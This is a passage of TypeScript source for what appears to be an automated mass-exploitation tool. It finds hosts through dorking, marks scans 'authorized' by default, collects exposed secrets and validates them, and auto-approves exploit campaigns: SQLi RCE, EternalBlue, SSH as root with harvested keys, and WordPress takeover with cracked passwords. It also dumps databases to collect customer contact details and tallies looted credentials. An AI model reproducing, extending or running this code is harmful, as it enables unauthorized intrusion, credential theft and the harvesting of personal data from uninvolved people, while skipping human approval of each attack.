              if (armed) console.log(`[hunt ${huntId}] prepared ${armed} campaign(s) on ${v.hostname}`);
            } catch (e) {
              console.error(`[hunt ${huntId}] auto-arm failed for ${v.hostname}:`, (e as Error).message);
            }
          }
          if (hunt.reportMode !== "HACK") {
            try {
              const { generateReportsForScan } = await import("../reports/bugbounty");
              const created = await generateReportsForScan(ownerId, websiteScanId, { minSeverity: "HIGH" });
              if (created) console.log(`[hunt ${huntId}] drafted ${created} bug bounty report(s) for ${v.hostname}`);
            } catch (e) {
              console.error(`[hunt ${huntId}] report drafting failed for ${v.hostname}:`, (e as Error).message);
            }
          }
        }
      }

      // ---- Phase 2c: contact hunts — scrape public contacts, auto-arm SQLi,
      // then harvest customer rows from the dumped evidence ----
      if (hunt.kind === "CONTACT") {
        try {
          const scraped = await scrapeContacts({
            userId: ownerId,
            huntId,
            hostname: v.hostname,
            niche: hunt.keywords,
          });
          if (scraped) console.log(`[hunt ${huntId}] scraped ${scraped} contact(s) from ${v.hostname}`);
        } catch (e) {
          console.error(`[hunt ${huntId}] contact scrape failed for ${v.hostname}:`, (e as Error).message);
        }
        try {
          await autoArmAndHarvest(huntId, v, ownerId, hunt.keywords, policy);
        } catch (e) {
          console.error(`[hunt ${huntId}] auto-arm/harvest failed for ${v.hostname}:`, (e as Error).message);
        }
      }
    }

    // ---- Phase 3: AI/GPU infrastructure scans ----
    for (const v of verifiedInfra) {
      if (await cancelRequested(huntId)) {
        await finishCancelled(huntId, summaryBits.join(", "));
        return;
      }
      const port = v.port!;
      const ht = await prisma.huntTarget.findFirst({
        where: { huntId, hostname: v.hostname, verified: true, discoverySource: v.source, url: v.url },
        orderBy: { createdAt: "desc" },
      });
      const targetId = await createHuntScanTarget({
        userId: ownerId,
        name: `${v.hostname}:${port} (${v.serviceType ?? "AI infra"})`,
        type: "AIINFRA",
        reference: `${v.hostname}:${port}`,
        scanConfig: { type: "AIINFRA", host: v.hostname, ports: [port], authorized: true },
      });
      if (ht) {
        await prisma.huntTarget.update({ where: { id: ht.id }, data: { status: "SCANNING" } });
      }
      await sleep(INFRA_SCAN_STAGGER_MS);

      try {
        const infraScanId = await runScan(targetId, {
          type: "AIINFRA",
          host: v.hostname,
          ports: [port],
          authorized: true,
        });
        if (ht) {
          await prisma.huntTarget.update({ where: { id: ht.id }, data: { status: "DONE" } });
          await recordHuntScan(ht.id, infraScanId, "AIINFRA");
        }

        // ---- Phase 3b: active inference (opt-in, proven LLM endpoints only) ----
        const llmScanId =
          ht && hunt.activeInference ? await llmPass(huntId, ht.id, infraScanId, targetId) : null;

        const scanIds = llmScanId ? [infraScanId, llmScanId] : [infraScanId];
        if (hunt.autoHack) {
          try {
            const armed = await autoArmFindings(huntId, v.hostname, scanIds, ownerId, policy, proofGate);
            if (armed) console.log(`[hunt ${huntId}] auto-armed ${armed} exploit(s) on ${v.hostname}:${port}`);
          } catch (e) {
            console.error(`[hunt ${huntId}] infra auto-arm failed for ${v.hostname}:${port}:`, (e as Error).message);
          }
        }
        if (hunt.reportMode !== "HACK") {
          const { generateReportsForScan } = await import("../reports/bugbounty");
          for (const scanId of scanIds) {
            try {
              await generateReportsForScan(ownerId, scanId, { minSeverity: "HIGH" });
            } catch (e) {
              console.error(`[hunt ${huntId}] infra report drafting failed:`, (e as Error).message);
            }
          }
        }
      } catch (e) {
        if (ht) {
          await prisma.huntTarget.update({ where: { id: ht.id }, data: { status: "ERROR" } }).catch(() => null);
        }
        console.error(`[hunt ${huntId}] infra scan failed for ${v.hostname}:${port}:`, (e as Error).message);
      }
    }

    const finalCounts = await prisma.huntTarget.aggregate({
      where: { huntId },
      _count: { _all: true },
    });
    if (await cancelRequested(huntId)) {
      await finishCancelled(huntId, `${summaryBits.join(", ")}, ${finalCounts._count._all} total target rows`);
      return;
    }
    const assetStats = await huntAssetStats(huntId);
    const assetLine = indexedCandidates.length
      ? `assets discovered ${indexedCandidates.length} -> verified ${assetStats.verified} -> scanned ${assetStats.scanned} -> proven ${assetStats.proven}`
      : null;
    const gateLine = proofGate.stopped
      ? `proof gate stopped after ${proofGate.stopAfter} consecutive failures`
      : null;
    await prisma.vulnHunt.update({
      where: { id: huntId },
      data: {
        status: "DONE",
        summary: `${[...summaryBits, assetLine, gateLine].filter(Boolean).join(", ")}, ${finalCounts._count._all} total target rows`,
      },
    });
    if (hunt.scheduleId) {
      // Attribute value to this hunt through its HuntScan rows, exploit runs and
      // dumps, instead of counting every owner-wide write during the window.
      const scanRows = await prisma.huntScan.findMany({
        where: { huntTarget: { huntId } },
        select: { scanId: true },
      });
      const scanIds = [...new Set(scanRows.map((row) => row.scanId))];
      let credentialsNew = 0;
      let dumpsNew = 0;
      if (scanIds.length) {
        const runRows = await prisma.exploitRun.findMany({
          where: { finding: { scanId: { in: scanIds } } },
          select: { id: true },
        });
        const runIds = [...new Set(runRows.map((row) => row.id))];
        const dumpRows = await prisma.sqlDump.findMany({
          where: {
            userId: ownerId,
            OR: [
              { scanId: { in: scanIds } },
              ...(runIds.length ? [{ runId: { in: runIds } }] : []),
            ],
          },
          select: { id: true },
        });
        const secretRows = await prisma.harvestedSecret.findMany({
          where: { userId: ownerId, scanId: { in: scanIds } },
          select: { id: true },
        });
        const dumpIds = dumpRows.map((row) => row.id);
        const secretIds = secretRows.map((row) => row.id);
        dumpsNew = dumpIds.length;
        const credentialFilters = [
          ...(dumpIds.length ? [{ sourceKind: "DUMP", sourceId: { in: dumpIds } }] : []),
          ...(secretIds.length ? [{ sourceKind: { in: ["HARVEST", "GIT", "FILE"] }, sourceId: { in: secretIds } }] : []),
        ];
        if (credentialFilters.length) {
          credentialsNew = await prisma.lootCredential.count({
            where: { userId: ownerId, OR: credentialFilters },
          });
        }
      }
      await prisma.vulnHunt.update({ where: { id: huntId }, data: { credentialsNew, dumpsNew } }).catch(() => null);
    }
  } catch (e) {
    await prisma.vulnHunt
      .update({
        where: { id: huntId },
        data: { status: "ERROR", error: (e as Error).message.slice(0, 2000) },
      })
      .catch(() => null);
  }
}

// ── Hunt passes: secrets + AI/GPU infra ───────────────────────────────────

async function cancelRequested(huntId: string): Promise<boolean> {
  const row = await prisma.vulnHunt.findUnique({ where: { id: huntId }, select: { cancelRequested: true } });
  return Boolean(row?.cancelRequested);
}

async function finishCancelled(huntId: string, summary: string): Promise<void> {
  await prisma.vulnHunt.update({
    where: { id: huntId },
    data: { status: "CANCELLED", summary: `${summary}, cancelled by operator` },
  }).catch(() => null);
  await prisma.huntTarget.updateMany({
    where: { huntId, status: { in: ["VERIFIED", "SCANNING"] } },
    data: { status: "INTERRUPTED" },
  }).catch(() => null);
}

/** Count unique indexed asset lifecycles and persist proven status. */
async function huntAssetStats(huntId: string): Promise<{ verified: number; scanned: number; proven: number }> {
  const targets = await prisma.huntTarget.findMany({
    where: { huntId, assetId: { not: null } },
    select: {
      assetId: true,
      verified: true,
      scans: { select: { scanId: true } },
    },
  });
  const verified = new Set(targets.filter((t) => t.verified).map((t) => t.assetId!));
  const scannedIds = new Set(targets.filter((t) => t.scans.length > 0).map((t) => t.assetId!));
  const scanToAsset = new Map<string, string>();
  for (const target of targets) {
    for (const scan of target.scans) scanToAsset.set(scan.scanId, target.assetId!);
  }
  const runs = scanToAsset.size
    ? await prisma.exploitRun.findMany({
        where: { scanId: { in: [...scanToAsset.keys()] }, success: true },
        select: { scanId: true },
      })
    : [];
  const provenIds = new Set(runs.map((run) => scanToAsset.get(run.scanId)).filter((id): id is string => !!id));
  if (provenIds.size) {
    await prisma.discoveredAsset
      .updateMany({
        where: { id: { in: [...provenIds] } },
        data: { status: "ACCESS_PROVEN" },
      })
      .catch(() => null);
  }
  return { verified: verified.size, scanned: scannedIds.size, proven: provenIds.size };
}

/** Fetch a page body (SSRF-guarded, browser UA, short timeout). */
async function fetchPage(url: string): Promise<string | null> {
  try {
    const { assertPublicUrl } = await import("../scanners/ssrf");
    const u = await assertPublicUrl(url);
    const controller = new AbortController();
    const t = setTimeout(() => controller.abort(), 12_000);
    try {
      const res = await fetch(u, {
        signal: controller.signal,
        redirect: "follow",
        headers: {
          "User-Agent":
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
          Accept: "text/html,application/xhtml+xml,*/*;q=0.8",
        },
      });
      return (await res.text().catch(() => "")).slice(0, 500_000);
    } finally {
      clearTimeout(t);
    }
  } catch {
    return null;
  }
}

/**
 * Secrets pass: fetch the homepage + a few likely-leaky paths and run the
 * shared secret detector (API keys, wallets, private keys, connection
 * strings). Findings attach to the WEBSITE scan the hunt just ran.
 */
async function huntSecretsPass(v: VerifiedTarget, websiteScanId: string, ownerId: string): Promise<void> {
  const { detectSecrets } = await import("../scanners/secrets");

  const leakPaths = ["/", "/.env", "/.git/config", "/config.json", "/config.js", "/wp-config.php", "/app.js", "/robots.txt"];
  const found = new Map<
    string,
    { masked: string; provider: string; label: string; type: string; detectorId: string; secret: string; source: string }
  >();
  for (const path of leakPaths) {
    const url = `https://${v.hostname}${path}`;
    const body = await fetchPage(url);
    if (!body) continue;
    for (const s of detectSecrets(body)) {
      if (!found.has(s.masked)) {
        found.set(s.masked, {
          masked: s.masked,
          provider: s.provider,
          label: s.label,
          type: s.type,
          detectorId: s.detectorId,
          secret: s.secret,
          source: url,
        });
      }
    }
  }
  if (!found.size) return;
  for (const s of found.values()) {
    await persistHuntSecrets(ownerId, websiteScanId, s.source, [s]).catch(() => 0);
  }

  // Prove a few are live instead of dumping patterns and calling them secrets.
  const { validateSecret } = await import("../scanners/secrets");
  const live = new Set<string>();
  let checked = 0;
  for (const s of found.values()) {
    if (checked >= 4) break;
    if (!s.secret) continue;
    checked++;
    try {
      const v = await validateSecret({ detectorId: s.detectorId, secret: s.secret } as Parameters<typeof validateSecret>[0]);
      if (v.status === "active") live.add(s.masked);
    } catch {
      /* provider unreachable — stay "unvalidated" */
    }
  }

  const scan = await prisma.scan.findUnique({ where: { id: websiteScanId } });
  if (!scan) return;
  await prisma.finding.create({
    data: {
      scanId: scan.id,
      severity: "HIGH",
      title: "Publicly exposed secret material (hunt pass)",
      description:
        "Credential-shaped material (API keys / wallets / private keys / connection strings) " +
        "detected in public pages or exposed config files. Rotate anything still live.",
      evidence: `Secrets found on ${v.hostname}:\n` +
        [...found.values()]
          .map((s) => `- ${live.has(s.masked) ? "[LIVE] " : ""}[${s.provider}] ${s.label}: ${s.masked}`)
          .join("\n"),
      category: "SECRETS",
    },
  });
}

/**
 * Dork exposure pass: `site:` dorks surface files the crawler never links to
 * (.env, dumps, backups, Index-of listings). Downloads are capped and only
 * same-host results are consumed.
 */
async function exposurePass(
  huntId: string,
  v: VerifiedTarget,
  websiteScanId: string,
  budget: DorkBudget,
  ownerId: string
): Promise<void> {
  const { detectSecrets } = await import("../scanners/secrets");
  const found = new Map<string, { masked: string; provider: string; label: string }>();
  const sources = new Set<string>();
  let downloads = 0;

  for (const q of exposureQueries(v.hostname)) {
    if (budget.left <= 0 || downloads >= 6) break;
    budget.left--;
    const hits = await dork(q, "EXPOSURE", { limit: 10 }).catch(() => []);
    for (const h of hits) {
      const sameHost = h.hostname === v.hostname || h.hostname.endsWith(`.${v.hostname}`);
      // Off-host noise is the norm when engines drop `site:` — only keep ours.
      if (!sameHost) continue;
      await saveHit(huntId, { ...h, niche: v.hostname });
      if (downloads >= 6) continue;
      downloads++;
      const body = await fetchPage(h.url);
      if (!body) continue;
      const detectedHere = detectSecrets(body);
      for (const s of detectedHere) {
        if (!found.has(s.masked)) found.set(s.masked, { masked: s.masked, provider: s.provider, label: s.label });
      }
      if (detectedHere.length) {
        sources.add(h.url);
        await persistHuntSecrets(ownerId, websiteScanId, h.url, detectedHere).catch(() => 0);
      }
    }
  }
  if (!found.size) {
    await finishDorkScan(websiteScanId, `${downloads} indexed file(s) checked, no credentials`, 0);
    return;
  }

  await prisma.finding.create({
    data: {
      scanId: websiteScanId,
      severity: "HIGH",
      category: "SECRETS",
      title: "Credential material in search-indexed files",
      description:
        "Search-engine dorking found files on this host that the crawler never links to and that contain " +
        "credential-shaped material (a dork-exposed .env, dump or config). Rotate anything still live.",
      evidence:
        `Host: ${v.hostname}\n` +
        [...sources].slice(0, 5).map((s) => `File: ${s}`).join("\n") +
        "\n\n" +
        [...found.values()].map((s) => `- [${s.provider}] ${s.label}: ${s.masked}`).join("\n"),
    },
  });
  await finishDorkScan(
    websiteScanId,
    `${found.size} credential(s) in ${downloads} indexed file(s)`,
    75
  );
}

/**
 * Pick a chat-completion URL from the AI-infra findings. Only services that
 * actually serve a model qualify — a Ray dashboard is not an LLM endpoint.
 */
function llmEndpointFromFindings(
  findings: Array<{ title: string; category: string; evidence: string | null }>
): string | null {
  for (const f of findings) {
    const url = (f.evidence ?? "").match(/https?:\/\/[^\s"'<>]+/)?.[0];
    if (!url) continue;
    if (/openai-compatible/i.test(f.title)) {
      try {
        const u = new URL(url);
        return `${u.protocol}//${u.host}/v1/chat/completions`;
      } catch {
        continue;
      }
    }
    if (/ollama/i.test(f.title)) {
      try {
        const u = new URL(url);
        return `${u.protocol}//${u.host}/api/chat`;
      } catch {
        continue;
      }
    }
  }
  return null;
}

/**
 * Active-inference pass: run an LLM probe against a model endpoint the infra
 * scan proved exists. Opt-in because it makes the target's GPU generate tokens.
 */
async function llmPass(
  huntId: string,
  huntTargetId: string,
  infraScanId: string,
  targetId: string
): Promise<string | null> {
  const findings = await prisma.finding.findMany({
    where: { scanId: infraScanId },
    select: { title: true, category: true, evidence: true },
  });
  const endpoint = llmEndpointFromFindings(findings);
  if (!endpoint) return null;
  try {
    const scanId = await runScan(targetId, { type: "LLM", url: endpoint, authorized: true });
    await recordHuntScan(huntTargetId, scanId, "LLM");
    console.log(`[hunt ${huntId}] LLM probe run against ${endpoint}`);
    return scanId;
  } catch (e) {
    console.error(`[hunt ${huntId}] LLM pass failed for ${endpoint}:`, (e as Error).message);
    return null;
  }
}

/**
 * Auto-hack policy: prepare, approve and execute campaigns for certified,
 * scopeable proposals. Only connectors with an approval contract are used;
 * all other legacy modules remain quarantined. The hunt's exploitBudget caps
 * how many campaigns one hunt may dispatch. Returns the number executed.
 */
/** Map an auto-armable finding to its certified connector (or null). */
function autoConnectorFor(kind: ExploitKind, blob: string): CertifiedConnector | null {
  if (kind === "SQLI") return "SQLI_RCE";
  if (kind === "LFI") return "LFI_READ";
  if (kind === "SSH") return "SSH_EXEC";
  if (kind === "DBTAKEOVER") {
    // Decoy/honeypot findings are low value: never burn campaign budget on them.
    if (/\bdecoy\b|\bhoneypot\b/i.test(blob)) return null;
    // Only arm when the finding actually asserts unauthenticated access:
    // port-open guesses burn campaign budget on auth-required databases.
    if (!/\bunauthenticated\b|no auth(?:entication)?|without auth/i.test(blob)) return null;
    if (/\bunconfirmed\b|\bnot\b[^.]{0,40}\bconfirmed|not anonymously|requires auth/i.test(blob)) return null;
    if (/\bmongo(?:db)?\b/i.test(blob)) return "MONGO_READ";
    if (/\bredis\b/i.test(blob)) return "REDIS_READ";
    if (/\belastic(?:search)?\b/i.test(blob)) return "ELASTIC_READ";
    return null; // PostgreSQL/MySQL reads need an operator-supplied credential.
  }
  if (kind === "RUNPOD") {
    if (/\bjupyter\b/i.test(blob)) return "JUPYTER_EXEC";
    if (/\bdocker\b/i.test(blob)) return "DOCKER_EXEC";
    if (/\bray\b/i.test(blob)) return "RAY_EXEC";
    if (/\bollama\b/i.test(blob) || /openai-compatible/i.test(blob)) return "OLLAMA_HOST";
    return null;
  }
  // WordPress admin takeover: only when the auth probe cracked a credential
  // on this site — the connector needs one explicit login.
  if (kind === "ADMINPANEL") {
    return /\bwordpress\b|\bwp-login\b|\bwp-admin\b/i.test(blob) ? "WORDPRESS_ADMIN" : null;
  }
  // Findings that need no operator-supplied secret: safe to auto-arm within
  // the hunt's existing budget/policy.
  if (kind === "SSTI") return "SSTI_ECHO";
  if (kind === "CRLF") return "CRLF_HEADER";
  if (kind === "OPENREDIRECT") return "OPEN_REDIRECT";
  if (kind === "HOSTHEADER") return "HOST_HEADER";
  if (kind === "XXE") return "XXE_READ";
  if (kind === "JWTFORGE") return "JWT_FORGE";
  if (kind === "SMUGGLE") return "REQ_SMUGGLE";
  if (kind === "NEMESIIS") return "NEMESIIS_RCE";
  if (kind === "REACT2SHELL") return "REACT2SHELL_RCE";
  if (kind === "WPMCP") return "WPMCP_ADMIN";
  if (kind === "WSUS") return "WSUS_RCE";
  if (kind === "GRAV") return "GRAV_SSTI";
  if (kind === "ETERNALBLUE") return "ETERNALBLUE_RCE";
  if (kind === "G4F") return "G4F_EXEC";
  if (kind === "MCPPY") return "MCP_PY_EXEC";
  if (kind === "ROLLER") return "ROLLER_OGNL_RCE";
  if (kind === "WEBMIN") return "WEBMIN_PAM_RCE";
  if (kind === "DAPTIN") return "DAPTIN_OLRIC_CACHE";
  return null;
}

async function autoArmFindings(
  huntId: string,
  hostname: string,
  scanIds: string[],
  ownerId: string,
  policy: HuntPolicy,
  proofGate?: ProofGate
): Promise<number> {
  if (proofGate?.stopped) return 0;
  if (process.env.PARASIITE_HUNT_PAUSED === "1") return 0;
  const owner = await prisma.user.findUnique({ where: { id: ownerId }, select: { exploitsEnabled: true } });
  if (!owner?.exploitsEnabled) return 0;
  if (!scanIds.length) return 0;

  const hunt = await prisma.vulnHunt.findUnique({ where: { id: huntId }, select: { exploitBudget: true } });
  const cap = Math.max(1, Math.min(hunt?.exploitBudget ?? 10, 25));

  const findings = await prisma.finding.findMany({
    where: { scanId: { in: scanIds } },
    select: { id: true, title: true, severity: true, category: true, description: true, evidence: true, scanId: true },
  });

  // Novelty-first ordering: findings whose class never appeared on this target
  // before are 0day candidates and get armed first within the budget. Stable
  // sort keeps severity/DB order for everything else.
  const huntScans = await prisma.scan.findMany({ where: { id: { in: scanIds } }, select: { targetId: true } });
  const huntTargetIds = [...new Set(huntScans.map((s) => s.targetId))];
  if (huntTargetIds.length === 1) {
    const previous = await prisma.finding.findMany({
      where: { scan: { targetId: huntTargetIds[0]! }, scanId: { notIn: scanIds } },
      select: { category: true, title: true },
    });
    const seenBefore = new Set(previous.map(findingSignature));
    findings.sort((a, b) => Number(seenBefore.has(findingSignature(b))) - Number(seenBefore.has(findingSignature(a))));
  }

  const seenKinds = new Set<string>();
  let armed = 0;
  // Scan evidence is read lazily — only needed when a finding turns out to be
  // a WordPress admin panel with a cracked credential in the auth-probe log.
  let evidenceCache: string | null = null;
  const scanEvidenceText = async (): Promise<string> => {
    if (evidenceCache === null) {
      const rows = await prisma.scan.findMany({ where: { id: { in: scanIds } }, select: { evidence: true } });
      evidenceCache = rows.map((r) => r.evidence ?? "").join("\n");
    }
    return evidenceCache;
  };
  for (const f of findings) {
    if (armed >= cap) break;
    if (proofGate?.stopped) break;
    const kind = detectExploitKind(f);
    if (!kind || seenKinds.has(kind)) continue;
    const blob = `${f.title} ${f.description}`;
    const connector = autoConnectorFor(kind, blob);
    if (!connector) continue; // uncertified modules must not escape into legacy execution
    // A WordPress takeover needs the cracked credential; without one the
    // finding stays manual instead of burning a campaign slot.
    let wpCred: { username: string; password: string } | null = null;
    if (connector === "WORDPRESS_ADMIN" || connector === "GRAV_SSTI") {
      const ev = await scanEvidenceText();
      const m = ev.match(/CRACKED via [^:\n]{1,40}: username="([^"\n]{1,64})" password="([^"\n]{1,128})"/);
      if (!m) continue;
      wpCred = { username: m[1]!, password: m[2]! };
    }
    // Ollama needs one explicit model id before the plan can be approved:
    // list the models the unauthenticated host exposes and pick the first.
    let ollamaModel = "";
    if (connector === "OLLAMA_HOST") {
      try {
        const { candidatePlan } = await import("../campaigns/connectors");
        const cand = candidatePlan("OLLAMA_HOST", f);
        if (!cand || cand.connector !== "OLLAMA_HOST") continue;
        const { assertPublicUrl } = await import("../scanners/ssrf");
        const getJson = async (url: string): Promise<string> => {
          const safe = await assertPublicUrl(url);
          const controller = new AbortController();
          const timer = setTimeout(() => controller.abort(), 8_000);
          try {
            const res = await fetch(safe, { signal: controller.signal, headers: { Accept: "application/json" } });
            return (await res.text().catch(() => "")).slice(0, 30_000);
          } finally {
            clearTimeout(timer);
          }
        };
        try {
          const raw = await getJson(`${cand.target.baseUrl}/api/tags`);
          const parsed = JSON.parse(raw) as { models?: Array<{ name?: string; model?: string }> };
          ollamaModel = String(parsed.models?.[0]?.name ?? parsed.models?.[0]?.model ?? "").trim();
        } catch { /* not native Ollama */ }
        if (!ollamaModel) {
          try {
            const raw = await getJson(`${cand.target.baseUrl}/v1/models`);
            const parsed = JSON.parse(raw) as { data?: Array<{ id?: string }> };
            ollamaModel = String(parsed.data?.[0]?.id ?? "").trim();
          } catch { /* not OpenAI-compatible */ }
        }
      } catch {
        ollamaModel = "";
      }
      if (!ollamaModel || !/^[A-Za-z0-9._:/-]{1,160}$/.test(ollamaModel)) continue;
    }
    seenKinds.add(kind);
    try {
      // SSH needs a credential: match a harvested PEM private key, bounded to
      // two common usernames. No key means the finding stays manual.
      let sshKey = "";
      let sshUsernames: string[] = [];
      if (connector === "SSH_EXEC") {
        const secrets = await prisma.harvestedSecret.findMany({
          where: { userId: ownerId, type: "private_key" },
          orderBy: { createdAt: "desc" },
          take: 5,
          select: { ciphertext: true, sourceUrl: true },
        });
        const { openSecret } = await import("../campaigns/vault");
        const { keyMatchesHost } = await import("./ssh-match");
        for (const secret of secrets) {
          try {
            const text = openSecret(secret.ciphertext);
            if (/-----BEGIN [A-Z ]*PRIVATE KEY-----/.test(text) && keyMatchesHost(secret.sourceUrl, hostname)) {
              sshKey = text;
              break;
            }
          } catch {
            /* undecryptable row */
          }
        }
        if (!sshKey) continue;
        sshUsernames = ["root", "ubuntu"];
      }
      const { prepareCampaign, approveCampaign, runCampaignNow } = await import("../campaigns/service");
      const campaign = await prepareCampaign(ownerId, {
        findingId: f.id,
        connector,
        storeSecrets: policy.storeSecrets,
        autoReport: policy.autoReport,
        persistence: policy.persistence,
        autoDump: policy.autoDump,
        ...(connector === "SSH_EXEC"
          ? { credential: { username: sshUsernames[0]!, password: "" }, privateKey: sshKey, usernames: sshUsernames }
          : wpCred
            ? { credential: wpCred }
            : {}),
        ...(connector === "OLLAMA_HOST" ? { model: ollamaModel } : {}),
      });
      // Auto-approval is explicit policy, not an implicit bypass: the exact plan
      // hash is still computed, stored and audited before dispatch.
      await approveCampaign(ownerId, campaign.id, campaign.planHash);
      const claimed = await runCampaignNow(campaign.id);
      armed++;
      if (proofGate) {
        const step = await prisma.campaignStep.findFirst({
          where: { campaignId: campaign.id },
          select: { proof: { select: { id: true, negativeControl: true } } },
        });
        const proven = claimed && !!step?.proof && !step.proof.negativeControl;
        if (proven) {
          proofGate.failed = 0;
          void import("../notify")
            .then((m) => m.notifyTelegram(`✅ ${connector} on ${hostname} — access proven (${kind})`))
            .catch(() => null);
        } else {
          proofGate.failed++;
          if (proofGate.stopAfter > 0 && proofGate.failed >= proofGate.stopAfter) {
            proofGate.stopped = true;
          }
        }
      }
    } catch (e) {
      console.error(`[hunt ${huntId}] auto campaign ${kind} for ${hostname}:`, (e as Error).message);
      if (proofGate) {
        proofGate.failed++;
        if (proofGate.stopAfter > 0 && proofGate.failed >= proofGate.stopAfter) proofGate.stopped = true;
      }
    }
  }
  return armed;
}

/**
 * CONTACT hunts: find SQLi findings from the hunt's website scan and auto-arm
 * the SQLi exploit (dump mode), then harvest customer emails/phones from the
 * dumped evidence into ContactLead rows (source=EXTRACTED).
 *
 * If the owner has not enabled exploit arming, this silently skips — contacts
 * then come from the public scrape only.
 */
async function autoArmAndHarvest(
  huntId: string,
  v: VerifiedTarget,
  ownerId: string,
  niche: string,
  policy: HuntPolicy
): Promise<void> {
  const owner = await prisma.user.findUnique({ where: { id: ownerId }, select: { exploitsEnabled: true } });
  if (!owner?.exploitsEnabled) return; // arming disabled — scrape-only hunt

  const ht = await prisma.huntTarget.findFirst({
    where: { huntId, hostname: v.hostname, verified: true, scanId: { not: null } },
    orderBy: { createdAt: "desc" },
  });
  if (!ht?.scanId) return;

  const findings = await prisma.finding.findMany({
    where: { scanId: ht.scanId },
    select: { id: true, title: true, severity: true, category: true, description: true, evidence: true },
  });
  // SQLi dumps (pipe-delimited rows) carry the richest customer data; DB-takeover
  // evidence (Elastic docs, memcached stats) can also hold contacts.
  const armable =
    findings.find((f) => detectExploitKind(f) === "SQLI") ?? findings.find((f) => detectExploitKind(f) === "DBTAKEOVER");
  if (!armable) return;

  // Auto-hack may already have armed this exact exploit a moment ago; re-arming
  // would hit the per-finding cooldown. Reuse the fresh successful run instead.
  const existing = await prisma.exploitRun.findFirst({
    where: {
      scanId: ht.scanId,
      success: true,
      kind: { in: ["SQLI", "DBTAKEOVER"] },
      createdAt: { gt: new Date(Date.now() - 30 * 60_000) },
    },
    orderBy: { createdAt: "desc" },
  });

  try {
    let runId = existing?.id ?? null;
    if (!runId) {
      if (detectExploitKind(armable) !== "SQLI") {
        console.log(`[hunt ${huntId}] ${v.hostname}: non-SQLi data campaign needs explicit credentials; no payload dispatched`);
        return;
      }
      // CONTACT hunts auto-approve like VULN hunts so extraction can continue
      // in the same run instead of waiting for an operator click.
      const { prepareCampaign, approveCampaign, runCampaignNow } = await import("../campaigns/service");
      const campaign = await prepareCampaign(ownerId, {
        findingId: armable.id,
        connector: "SQLI_RCE",
        storeSecrets: policy.storeSecrets,
        autoReport: policy.autoReport,
        persistence: policy.persistence,
        autoDump: policy.autoDump,
      });
      await approveCampaign(ownerId, campaign.id, campaign.planHash);
      await runCampaignNow(campaign.id);
      const step = await prisma.campaignStep.findFirst({
        where: { campaignId: campaign.id, runId: { not: null } },
        orderBy: { createdAt: "asc" },
        select: { runId: true },
      });
      runId = step?.runId ?? null;
      if (!runId) return;
    }
    const run = await prisma.exploitRun.findUnique({ where: { id: runId } });
    if (run?.success && run.evidence) {
      const harvested = await harvestExtractedContacts({
        userId: ownerId,
        huntId,
        orgName: v.hostname,
        orgUrl: v.url,
        niche,
        evidence: run.evidence,
        exploitRunId: runId,
      });
      if (harvested) console.log(`[hunt ${huntId}] harvested ${harvested} customer contact(s) from ${v.hostname}`);
    }
  } catch (e) {
    console.error(`[hunt ${huntId}] SQLi auto-arm for ${v.hostname}:`, (e as Error).message);
  }
}
